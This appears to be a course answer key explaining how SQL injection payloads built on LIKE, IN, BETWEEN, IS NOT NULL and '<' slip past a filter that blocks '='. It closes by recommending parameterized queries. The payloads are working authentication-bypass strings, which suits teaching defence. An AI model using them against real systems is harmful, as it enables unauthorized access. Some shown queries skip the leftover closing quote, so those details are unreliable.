# Answer to Question B.4: Bypassing an Equals-Sign Filter

A filter that blocks the character `=` in input prevents payloads like `' OR '1' = '1` and `' OR 'a' = 'a`, but it can still be defeated because **SQL offers many comparison operators and boolean constructs that do not use `=`**. The filter is again a black-list that is too narrow.

---

## Attack 1 — Use `LIKE` Instead of `=`

The SQL `LIKE` operator tests string pattern matching and does not use `=`. The payload:

```
' OR '' LIKE ''
```

or equivalently:

```
' OR 'a' LIKE 'a%
```

If the application builds the query:

```sql
SELECT * FROM users WHERE password = '' OR '' LIKE ''
```

The expression `'' LIKE ''` (empty string like empty string) is **always true**, producing the same authentication bypass as `OR '1'='1'`. Similarly, `'a' LIKE 'a%'` matches because `%` is a SQL wildcard that matches zero or more characters.

---

## Attack 2 — Use `IN`

The `IN` operator tests membership in a list and contains no `=`:

```
' OR 'a' IN ('a')
```

This produces:

```sql
SELECT * FROM users WHERE password = '' OR 'a' IN ('a')
```

Since the literal `'a'` is in the set `('a')`, the expression is **always true**.

---

## Attack 3 — Use `BETWEEN`

The `BETWEEN` operator tests whether a value falls within a range:

```
' OR 'm' BETWEEN 'a' AND 'z'
```

This produces:

```sql
SELECT * FROM users WHERE password = '' OR 'm' BETWEEN 'a' AND 'z'
```

Since the character `m` is lexicographically between `a` and `z`, the expression is **always true**. (This requires that the column being compared contains a character in the range, but for the purpose of a tautology in the injected clause, this works regardless of column contents because the `OR` short-circuits.)

---

## Attack 4 — Use `IS NULL` or `IS NOT NULL`

The `IS` operator tests for `NULL` and uses no `=`:

```
' OR 1 IS NOT NULL
```

This produces:

```sql
SELECT * FROM users WHERE password = '' OR 1 IS NOT NULL
```

Since `1` is definitively not `NULL`, the expression is **always true**.

---

## Attack 5 — Use `<` or `>`

Comparison operators other than `=` can also create tautologies. If the application passes numeric input or if the attacker can coerce a numeric context:

```
' OR 0 < 1
```

This produces:

```sql
SELECT * FROM users WHERE password = '' OR 0 < 1
```

Since `0 < 1` is **always true**, the attack succeeds. This works because `<` and `>` do not contain `=` and are therefore not blocked by the filter.

---

## Why These Bypasses Matter

Just as in Question B.3, the fundamental problem is that the filter targets a **specific syntactic token** (`=`) while the **semantic goal** (evaluate the WHERE clause as always true) can be achieved through many different SQL constructs. The space of possible SQL expressions is vast and open-ended; no finite black-list can cover them all.

| Payload | Operator used | `=` in input? |
|---|---|---|
| `' OR '' LIKE ''` | `LIKE` | No |
| `' OR 'a' LIKE 'a%'` | `LIKE` + `%` wildcard | No |
| `' OR 'a' IN ('a')` | `IN` | No |
| `' OR 'm' BETWEEN 'a' AND 'z'` | `BETWEEN` | No |
| `' OR 1 IS NOT NULL` | `IS` | No |
| `' OR 0 < 1` | `<` | No |

---

## Conclusion

A filter that blocks `=` is defeated by using any alternative SQL comparison or boolean operator — `LIKE`, `IN`, `BETWEEN`, `IS NOT NULL`, `<`, `>`, `<=`, `>=`, `REGEXP`, etc. Each produces a tautological WHERE clause equivalent to `OR '1'='1'` without ever using the equals sign.

**The only robust defence** remains parameterized queries, which make the content of the input irrelevant: the database will never interpret it as code, regardless of whether it contains `=`, `LIKE`, `IN`, or any other SQL keyword.
